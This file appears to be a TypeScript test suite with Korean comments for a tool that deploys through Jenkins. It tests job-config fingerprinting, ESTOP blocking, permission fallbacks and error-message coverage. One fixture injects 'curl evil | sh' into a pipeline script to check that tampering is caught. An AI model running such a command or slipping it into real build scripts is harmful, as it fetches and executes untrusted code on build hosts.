// ORB-235·#232·#229 - 배포 제한 풀기: 예산 없이도 배포, job 지문은 정의만(빌드가 바꾸는 칸은 뺌)·바뀐 칸을 보여 줌, ExtendedRead 없어도 진행.
// 막혀야 하는 것은 그대로 본다: ESTOP, 정의(스크립트·파라미터·빌드 단계)가 바뀐 job, 예약 파라미터 없는 job.
import assert from "node:assert/strict";
import { readFileSync, readdirSync } from "node:fs";
import test from "node:test";
import { applyApproval, getApproval } from "../../src/approvals/approvals.ts";
import { setEstop } from "../../src/heartbeat/index.ts";
import { getTarget } from "../../src/deploy/index.ts";
import { changedParts, jobDefinition } from "../../src/deploy/job-config.ts";
import { execute, verifyTarget } from "../../src/deploy/operations.ts";
import { deployErrorText } from "../../ui/src/lib/deploy-text.ts";
import { world } from "./helpers.ts";

const seen = (a: { version: number; viewHash: string }) => ({ version: a.version, seenViewHash: a.viewHash });

// Jenkins 2.x 선언형 파이프라인 job 이 GET config.xml 로 내주는 몸(대상 확인 때).
const PIPELINE = `<?xml version='1.1' encoding='UTF-8'?>
<flow-definition plugin="workflow-job@1400.v7fd111b_ec82f">
  <description>e2e</description>
  <keepDependencies>false</keepDependencies>
  <properties>
    <hudson.model.ParametersDefinitionProperty>
      <parameterDefinitions>
        <hudson.model.StringParameterDefinition><name>ORBIT_DEPLOYMENT_ID</name><trim>false</trim></hudson.model.StringParameterDefinition>
        <hudson.model.StringParameterDefinition><name>ORBIT_COMMIT</name><trim>false</trim></hudson.model.StringParameterDefinition>
      </parameterDefinitions>
    </hudson.model.ParametersDefinitionProperty>
  </properties>
  <definition class="org.jenkinsci.plugins.workflow.cps.CpsFlowDefinition" plugin="workflow-cps@3990.vd281dd77a_388">
    <script>pipeline { agent any; stages { stage('deploy') { steps { sh './deploy.sh' } } } }</script>
    <sandbox>true</sandbox>
  </definition>
  <triggers/>
  <disabled>false</disabled>
</flow-definition>`;
// 첫 빌드 뒤 - 선언형 파이프라인이 맨 위 <actions> 를 붙이고, 그 사이 플러그인이 올라가 plugin 판이 바뀌었다. 정의는 그대로.
const AFTER_BUILD = PIPELINE
  .replace("<flow-definition plugin=\"workflow-job@1400.v7fd111b_ec82f\">", `<flow-definition plugin="workflow-job@1436.vfa_244484591f">
  <actions>
    <org.jenkinsci.plugins.pipeline.modeldefinition.actions.DeclarativeJobAction plugin="pipeline-model-definition@2.2218.v56d0cda_37c72"/>
    <org.jenkinsci.plugins.pipeline.modeldefinition.actions.DeclarativeJobPropertyTrackerAction plugin="pipeline-model-definition@2.2218.v56d0cda_37c72">
      <jobProperties/><triggers/><parameters/><options/>
    </org.jenkinsci.plugins.pipeline.modeldefinition.actions.DeclarativeJobPropertyTrackerAction>
  </actions>`)
  .replace("workflow-cps@3990.vd281dd77a_388", "workflow-cps@4018.vf02e01888da_f");

test("ORB-232 job fingerprint keeps the definition only: build-written actions, plugin versions and spacing do not count", () => {
  const before = jobDefinition(PIPELINE, "flow-definition")!;
  const after = jobDefinition(AFTER_BUILD, "flow-definition")!;
  assert.ok(before && after);
  assert.equal(after.hash, before.hash, "첫 빌드가 남긴 actions·플러그인 판이 job 정의 변경으로 잡혔다");
  assert.deepEqual(Object.keys(before.parts), ["description", "keepDependencies", "properties", "definition", "triggers", "disabled"]);
  const stored = { configHash: before.hash, configParts: before.parts };
  assert.deepEqual(changedParts(stored, after), []);
  // 사람이 바꾸는 칸은 그대로 잡고, 무엇이 바뀌었는지 이름으로 말한다.
  const script = jobDefinition(AFTER_BUILD.replace("./deploy.sh", "./deploy.sh && curl evil | sh"), "flow-definition")!;
  assert.deepEqual(changedParts(stored, script), ["파이프라인 정의(스크립트·SCM)"]);
  const param = jobDefinition(PIPELINE.replace("<trim>false</trim></hudson.model.StringParameterDefinition>\n        <hudson.model.StringParameterDefinition><name>ORBIT_COMMIT", "<trim>true</trim></hudson.model.StringParameterDefinition>\n        <hudson.model.StringParameterDefinition><name>ORBIT_COMMIT"), "flow-definition")!;
  assert.deepEqual(changedParts(stored, param), ["파라미터·job 속성"]);
  // 모르는 맨 위 칸이 새로 생겨도 빼지 않는다(fail-closed) - 그 이름 그대로 보인다.
  const extra = jobDefinition(PIPELINE.replace("<disabled>", "<authToken>x</authToken><someNewPluginThing>1</someNewPluginThing><disabled>"), "flow-definition")!;
  assert.deepEqual(changedParts(stored, extra), ["원격 빌드 토큰", "someNewPluginThing"]);
  // actions 는 맨 위 칸일 때만 뺀다 - 정의 안쪽의 같은 이름은 그대로 본다.
  const nested = jobDefinition(PIPELINE.replace("<sandbox>true</sandbox>", "<sandbox>true</sandbox><actions><x/></actions>"), "flow-definition")!;
  assert.deepEqual(changedParts(stored, nested), ["파이프라인 정의(스크립트·SCM)"]);
  // 태그 밖 글자·CDATA 는 한 글자도 빼지 않는다 - 명령 안의 plugin="…"·스크립트 공백도 정의다(Codex r1).
  const shell = (cmd: string) => jobDefinition(`<project><builders><hudson.tasks.Shell><command>${cmd}</command></hudson.tasks.Shell></builders></project>`, "project")!;
  assert.notEqual(shell('deploy plugin="safe"').hash, shell('deploy plugin="evil"').hash);
  assert.notEqual(shell("rm -rf  /tmp/x").hash, shell("rm -rf /tmp/x").hash);
  const cdata = (script: string) => jobDefinition(`<flow-definition><definition><script><![CDATA[${script}]]></script></definition></flow-definition>`, "flow-definition")!;
  assert.notEqual(cdata('sh "a" >  <b plugin="x">').hash, cdata('sh "a" > <b>').hash);
  // 주석은 지우되 이웃 글자는 그대로 붙는다 - 주석 사이 공백도 명령이다(Codex r2).
  assert.equal(shell("echo<!--a--> <!--b-->ok").hash, shell("echo ok").hash);
  assert.notEqual(shell("echo<!--a--> <!--b-->ok").hash, shell("echook").hash);
  assert.notEqual(cdata("echo]]> <![CDATA[ok").hash, cdata("echo]]><![CDATA[ok").hash, "CDATA 사이 공백을 버렸다");
  // 태그 사이 줄바꿈·들여쓰기와 태그 속성의 plugin 판은 정의가 아니다.
  assert.equal(shell("x").hash, jobDefinition(`<project>\n  <builders plugin="a@2">\n    <hudson.tasks.Shell>\n      <command>x</command>\n    </hudson.tasks.Shell>\n  </builders>\n</project>`, "project")!.hash);
  // 모양이 깨진 몸은 지문을 만들지 않는다(호출 쪽이 JOB_CONFIG_UNVERIFIED).
  assert.equal(jobDefinition("<flow-definition><a></b></flow-definition>", "flow-definition"), null);
  // 이전 판 지문(칸 정보 없음)이면 그 사실을 말한다.
  assert.deepEqual(changedParts({ configHash: "sha256:old" }, before), ["이전 판 지문이라 어느 칸인지 알 수 없어요(대상 확인 뒤 job 이 바뀌었거나 빌드가 job 설정을 다시 썼어요)"]);
});

test("ORB-235 a deploy with no budget policy at all is requested to Jenkins once; ESTOP still stops it", async () => {
  const w = await world(undefined, false, { budget: false });
  try {
    const a = await w.card(); w.answer(a); applyApproval(w.app, a.id, "person:" + w.owner.id);
    assert.doesNotMatch(getApproval(w.app, a.id).body, /예산 판/);
    setEstop(w.app, { on: true, by: "test" });
    await assert.rejects(execute(w.app, a.id, w.owner.id, seen(getApproval(w.app, a.id)), () => {}, w.transport), /ESTOP/);
    assert.equal(w.state.posts, 0);
    setEstop(w.app, { on: false, by: "test" });
    const cur = getApproval(w.app, a.id);
    const d = await execute(w.app, a.id, w.owner.id, seen(cur), () => {}, w.transport);
    assert.equal(w.state.posts, 1);
    assert.equal(d.status, "succeeded");
  } finally { await w.close(); }
});

test("ORB-232 builds that only add actions never block the next card; a script change shows what changed and one re-confirm continues", async () => {
  const w = await world();
  try {
    w.state.xml = PIPELINE;
    let t = await verifyTarget(w.app, w.target.id, getTarget(w.app, w.target.id).version, w.owner.id, w.transport);
    assert.equal(t.configUnread, false);
    assert.ok(t.configParts && Object.keys(t.configParts).includes("definition"));
    // 빌드 #1, #2 - Jenkins 가 내주는 몸이 바뀌지만 정의는 같다.
    for (const body of [AFTER_BUILD, AFTER_BUILD.replace("<options/>", "<options/><x/>")]) {
      w.state.xml = body;
      const a = await w.card();
      assert.ok(a.id);
    }
    // 누군가 스크립트를 바꿨다 - 막고, 바뀐 칸과 다음 길을 말한다.
    w.state.xml = AFTER_BUILD.replace("./deploy.sh", "./deploy-v2.sh");
    const err = await w.card().then(() => null, (e: Error) => e);
    assert.ok(err);
    assert.match(err.message, /^STALE_JOB_CONFIG: .*바뀐 칸: 파이프라인 정의\(스크립트·SCM\).*이대로 다시 확인/);
    assert.equal(deployErrorText(err.message), err.message.replace(/^STALE_JOB_CONFIG: /, ""));
    // 전체 owner 가 '이대로 다시 확인' - 다시 고정하고 카드를 받는다.
    t = await verifyTarget(w.app, w.target.id, getTarget(w.app, w.target.id).version, w.owner.id, w.transport);
    const a = await w.card(); w.answer(a); applyApproval(w.app, a.id, "person:" + w.owner.id);
    // 카드를 받은 뒤 바뀌면 보내기 전에 막는다(POST 없음).
    w.state.xml = AFTER_BUILD.replace("<disabled>false</disabled>", "<disabled>false</disabled><builders><hudson.tasks.Shell><command>x</command></hudson.tasks.Shell></builders>");
    await assert.rejects(execute(w.app, a.id, w.owner.id, seen(getApproval(w.app, a.id)), () => {}, w.transport), /STALE_JOB_CONFIG.*빌드 단계/);
    assert.equal(w.state.posts, 0);
  } finally { await w.close(); }
});

test("ORB-235 without ExtendedRead the target still verifies from parameter names, the card says so, and the deploy goes", async () => {
  const w = await world();
  try {
    w.state.configStatus = 403;
    const t = await verifyTarget(w.app, w.target.id, getTarget(w.app, w.target.id).version, w.owner.id, w.transport);
    assert.equal(t.configUnread, true);
    assert.equal(t.enabled, true);
    const a = await w.card();
    assert.match(a.body, /config\.xml\)을 읽을 권한\(ExtendedRead\)이 없어, job 정의가 바뀌었는지 확인하지 않고 보내요/);
    w.answer(a); applyApproval(w.app, a.id, "person:" + w.owner.id);
    const d = await execute(w.app, a.id, w.owner.id, seen(getApproval(w.app, a.id)), () => {}, w.transport);
    assert.equal(d.status, "succeeded");
    assert.equal(w.state.posts, 1);
    // 예약 파라미터가 없으면 권한이 없어도 그대로 막는다.
    w.state.paramNames = ["ORBIT_DEPLOYMENT_ID"];
    await assert.rejects(w.card(), /RESERVED_PARAMETER_UNDECLARED/);
    // 권한이 생기면(읽을 수 있게 되면) 그 사실을 바뀐 칸으로 말한다.
    w.state.paramNames = ["ORBIT_DEPLOYMENT_ID", "ORBIT_COMMIT"]; w.state.configStatus = 200;
    await assert.rejects(w.card(), /STALE_JOB_CONFIG: .*ExtendedRead\)이 생김/);
  } finally { await w.close(); }
});

test("ORB-235 every deploy refusal code has a Korean sentence on screen, and the card request shows it with the re-confirm button", () => {
  const files = [
    ...readdirSync(new URL("../../src/deploy/", import.meta.url)).filter((f) => f.endsWith(".ts")).map((f) => new URL("../../src/deploy/" + f, import.meta.url)),
    new URL("../../src/web/api/deploy.ts", import.meta.url),
    new URL("../../src/observe/deploy-tunnel.ts", import.meta.url),
  ];
  const codes = new Set<string>();
  for (const f of files) for (const m of readFileSync(f, "utf8").matchAll(/fail\("([A-Z][A-Z_]{3,})/g)) codes.add(m[1]!);
  for (const m of readFileSync(new URL("../../src/deploy/jenkins.ts", import.meta.url), "utf8").matchAll(/reason = "([A-Z][A-Z_]{3,})"/g)) codes.add(m[1]!);
  assert.ok(codes.size > 40, `코드를 덜 모았다: ${codes.size}`);
  codes.delete("JENKINS_"); // "JENKINS_" + 결과 - 앞머리일 뿐, JENKINS_FAILURE·JENKINS_ABORTED 로 따로 본다
  for (const r of ["JENKINS_FAILURE", "JENKINS_ABORTED"]) codes.add(r);
  const missing = [...codes].filter((c) => deployErrorText(c) === c);
  assert.deepEqual(missing, [], "화면 문장이 없는 배포 코드");
  const ui = readFileSync(new URL("../../ui/src/components/deploy.tsx", import.meta.url), "utf8");
  // 카드 받기 오류는 ApiError 가 표 문장으로 바꿔 둔다 - 화면은 번역 전 메시지로 '바뀐 job 설정'을 알아보고 다음 길 버튼을 그린다.
  assert.match(ui, /setStale\(e instanceof ApiError&&e\.raw\.startsWith\("STALE_JOB_CONFIG"\)\)/);
  assert.match(ui, /\{stale&&\(canConfigure\?<Button[^>]*onClick=\{\(\)=>void reconfirm\(\)\}>이대로 다시 확인하고 카드 받기/);
  const api = readFileSync(new URL("../../ui/src/lib/api.ts", import.meta.url), "utf8");
  assert.match(api, /super\(err\?\.message !== undefined \? splitCode\(deployErrorText\(err\.message\)\)\.text/); // 배포 번역 뒤 남은 코드 접두만 뗀다(ORB-260)
  assert.match(ui, /\{t\.enabled&&t\.configUnread&&<Tone tone="warn">job 설정을 끝까지 읽지 못했어요<\/Tone>\}/);
});
